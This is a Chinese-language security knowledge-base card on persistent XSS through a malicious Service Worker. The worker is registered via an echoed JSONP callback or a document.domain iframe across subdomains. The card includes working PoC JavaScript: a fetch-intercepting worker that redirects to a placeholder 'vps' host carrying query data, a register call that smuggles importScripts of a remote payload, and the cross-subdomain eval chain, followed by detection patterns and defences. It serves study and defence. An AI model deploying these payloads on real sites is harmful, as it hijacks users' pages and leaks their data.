---
id: web-generic-xss-service-worker-persistent-response-rewrite
title: Service Worker 持久化 XSS：注册同源恶意 SW 拦截 fetch 改写响应，经 JSONP 回调或 document.domain 跨子域投递
type: scenario
domain: web
path: web/generic/xss
technique: service-worker-persistent-xss-response-rewrite
tags:
- xss
- service-worker
- persistence
- jsonp
- document-domain
- fetch-intercept
- browser
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V961
  verified_at: '2026-11-18T07:12:50+08:00'
  notes: 已对照原文全文与7张本地图（01-07.jpg 全读）核对：SW 注册条件（同源 JS、HTTPS/localhost、Content-Type 三值）、生命周期 install/activate、fetch 事件 respondWith 改写响应、JSONP callback=self.importScripts('vps/test.js') 作同源壳投递、document.domain 跨子域 iframe contentWindow.eval 注册链均与原文一致；图01/02/03 为进程/线程模型、图04 register 语法、图05 install/activate/控制页面生命周期、图06 事件集合、图07 addEventListener 参数，均背景示意无额外细节（staging notes 将 04/05 描述互换，属记录小瑕疵不影响卡内容）。卡内补充边界（Chromium 115 起移除 document.domain、Service-Worker-Allowed、隐私模式）准确。未验证点：JSONP 响应体在 importScripts 后跟一次调用会抛 TypeError 而注册仍完成的细节属原 writeup 意图的机制解释，未复现；原文未给受影响版本，未设 affected_versions；PoC 未执行；无 sources/source_url。dedup 候选（SW scope 卡 0.85、JSONP XSS 卡 0.83-0.87）均非同链，dedup_review 成立；dup-scan 无涉及本卡 pair。
url: /docs/web/generic/xss/web-generic-xss-service-worker-persistent-response-rewrite/
draft: false
kb_aliases:
- Service Worker XSS
- SW 持久化 XSS
- service worker 拦截响应注入脚本
- JSONP 注册 service worker
- document.domain 注册跨子域 SW
- xss
---

## 一句话结论

先用任意一次脚本执行机会（XSS、JSONP callback 回显、可上传 JS 的文件上传点）在目标源注册一个恶意 Service Worker：SW 在 `fetch` 事件里用 `event.respondWith(new Response(...))` 替换作用域内所有页面响应并注入脚本；注册记录长期保存在受害者浏览器，即使原始注入点被修复、页面关闭后重新访问，SW 仍会持续劫持响应，从而把一次性 XSS 变成持久化 XSS。跨子域场景可借 `document.domain` 放宽同源限制，在 xss 子域的 iframe 里对 auth 子域调用 `register`。

## 原理

- **SW 是浏览器内的可编程网络代理**：Service Worker 注册在「源 + 路径」下，运行在独立 worker 线程，能监听 `fetch` 事件并拦截作用域内的请求，用 `event.respondWith()` 返回任意构造的 `Response`；它不能访问 DOM，但可以完全决定页面拿到什么 HTML/脚本。
- **为什么持久**：注册状态由浏览器按源持久保存，页面关闭、导航离开甚至原始 XSS 被修复后，只要受害者再次访问作用域内页面，浏览器都会先唤醒该 SW 处理请求。攻击者因此不需要再次触发注入点，恶意脚本随每次页面加载执行；SW 还可把响应写入 Cache，使离线状态下也呈现恶意页面。清除需在浏览器端注销 SW 或清站点数据。
- **注册条件与投递方式**：`navigator.serviceWorker.register(url)` 要求脚本与页面**同源**、站点处于 Secure Context（HTTPS 或 localhost）、响应 Content-Type 为 JavaScript。攻击者常借用目标站自身的 JS 输出点当「同源壳」：JSONP 接口若原样回显 `callback` 参数，把 callback 设为 `self.importScripts('//vps/test.js')`，返回的响应体就是一段合法 JS，先由 `importScripts` 拉取 VPS 上的恶意 SW 主体（随后对 importScripts 返回值再调用会报错，但加载已完成）；任意允许上传/写入 JS 且能被同源访问的点也可直接当 SW 脚本 URL。
- **响应改写**：SW 的 `fetch` 监听器直接 `respondWith` 一个自定义 HTML，例如把 `location.search` base64 后跳转到攻击者服务器，或注入任意脚本、钓鱼表单；作用域内所有导航与子资源请求都可能被替换。
- **跨子域投递**：若 xss 子域与 auth 子域页面都设置 `document.domain` 为共同上级域，浏览器会放宽二者的同源判定；xss 页可创建指向 auth 子域的 iframe，在 `load` 后对其 `contentWindow` 执行 `eval`，从而以 auth 子域的身份调用 `navigator.serviceWorker.register(...)`，把 SW 注册到另一个子域。该链路由「一个子域的 XSS」扩展到「另一个子域的持久控制」。
- **边界**：SW 需要 HTTPS；Firefox 隐私模式下不可用；默认 scope 是 SW 脚本文档所在路径（更广的作用域需 `Service-Worker-Allowed` 响应头配合）；`document.domain` 已被现代浏览器逐步弃用（Chromium 115 起移除），跨子域变体在新版本浏览器上失效；同源 JSONP 壳若被 CSP `worker-src`/`script-src` 限制或接口对 callback 做白名单校验则无法注册。

## 触发条件

- 目标源存在至少一次可控脚本执行或可控 JS 输出：反射/存储 XSS、JSONP callback 原样回显、可上传并同源访问的 JS 文件等。
- 站点为 HTTPS（或 localhost），SW 脚本 URL 与页面同源且返回 JavaScript Content-Type。
- 受害者使用支持 Service Worker 的浏览器且非隐私模式；攻击者能托管 SW 主体（HTTPS，必要时允许跨源加载）。
- 跨子域变体额外要求两个子域都设置 `document.domain`，且浏览器尚未移除该特性。

## 利用步骤

1. 在目标源找到可执行 JS 的入口（XSS、JSONP callback 注入、上传 JS 等），确保受害者在目标源上下文运行攻击者代码一次。
2. 准备恶意 SW 主体脚本并托管（HTTPS）：注册 `install`/`activate` 事件，在 `fetch` 中对请求返回自定义 HTML 或外带数据。
3. 构造同源注册 URL：找一个原样回显 callback 的 JSONP 接口，把 callback 设为 `self.importScripts('//vps/test.js')`；或直接指向可同源访问的上传 JS。
4. 在受害者页面执行 `navigator.serviceWorker.register(注册URL)`，等待 install/activate 完成、SW 接管作用域。
5. 受害者此后访问作用域内任意页面，SW 的 fetch 处理返回恶意响应，脚本执行/数据外带，无需再次触发注入点。
6. 跨子域时：在 xss 子域设置 `document.domain`，创建 auth 子域 iframe，`load` 后在 `contentWindow` 中 eval 注册语句，把 SW 装到 auth 子域。

## PoC

恶意 SW 主体（部署在攻击者 HTTPS 服务器）：

```javascript
// test.js
self.addEventListener('install', function (event) {
    console.log('install ok!');
});
self.addEventListener('fetch', function (event) {
    event.respondWith(
        caches.match(event.request).then(function (res) {
            return new Response(
                '<script>location="//vps/?"+btoa(location.search)</script>',
                { headers: { 'Content-Type': 'text/html' } }
            );
        })
    );
});
```

借助同源 JSONP 回显注册 SW（callback 内容被拼进响应体执行）：

```javascript
navigator.serviceWorker.register(
    "/api/loginStatus?callback=self.importScripts('//vps/test.js')"
);
```

跨子域扩展（两个子域均设置 `document.domain` 后，经 iframe 在 auth 子域上下文注册）：

```javascript
document.domain = "example.com";
var ifr = document.createElement('iframe');
ifr.src = 'https://auth.example.com/';
ifr.addEventListener('load', function () {
    ifr.contentWindow.eval(
        "navigator.serviceWorker.register(\"/api/loginStatus?callback=self.importScripts('//vps/test.js')\")"
    );
});
document.body.appendChild(ifr);
```

（示例地址为占位符；实际投递 URL 需与目标同源且满足 HTTPS/Content-Type 要求。）

## 变体与关联

- 投递变体：存储型 XSS 评论/昵称字段、JSONP callback 注入、上传任意 JS 文件（同源可访问）、日志注入生成 JS 等，任何能产生同源 JS 响应的点都可作为 SW 脚本 URL。
- 载荷变体：fetch 中按 URL 条件返回正常页面（降低察觉）或注入键盘记录、表单劫持、二次 XSS；也可把请求 body/URL 外带。
- 跨子域变体：`document.domain` iframe eval（本卡）；若目标提供 postMessage 或共享父域脚本，也可作为跨子域注册通道。
- 关联：[[ctf-web-service-worker-double-decode-scope-navigation-preload]]（SW scope 混淆与 navigationPreload 读取私有页面，属 SW 的另一种攻击面）、[[web-generic-xss-csp-self-jsonp-callback-bypass]]（JSONP callback 作为 CSP 绕过通道）、[[web-generic-xss-jsonp-callback-html-content-type-reflected-xss]]（JSONP 回显型 XSS）。
- 边界：`document.domain` 从 Chromium 115 起被移除，跨子域链在现代浏览器失效；SW 仅能控制注册路径以下 scope（除非服务端返回 `Service-Worker-Allowed`）；隐私模式、禁 SW 策略下失效。

## 检测与防御

- 浏览器侧排查：DevTools → Application → Service Workers（或 `chrome://serviceworker-internals`）检查未知 SW；关注近期注册、脚本 URL 指向可疑路径/参数。
- 检测：日志与流量侧关注 `register(` 调用来源、JSONP 接口 callback 参数中出现 `importScripts`、`self.`、`navigator.serviceWorker` 等特征；监控上传目录中 JS 文件被当作同源脚本访问的行为；对 SW 脚本 URL 带查询参数（如 callback=）的注册请求告警。
- 防御：根治 XSS 与 JSONP 回显注入（callback 白名单、输出编码）；JSONP 接口改为受控的 JSON 接口并校验 Content-Type；CSP 使用 `worker-src`/`child-src` 限制 worker 脚本来源，并对返回的 JS 响应设置限制 `importScripts` 来源的 CSP；敏感站点可发送 `Clear-Site-Data: "storage"`（登出时清除 SW 与缓存）；对上传的 JS 文件强制 `Content-Disposition`/非脚本 Content-Type，禁止同源直接执行。
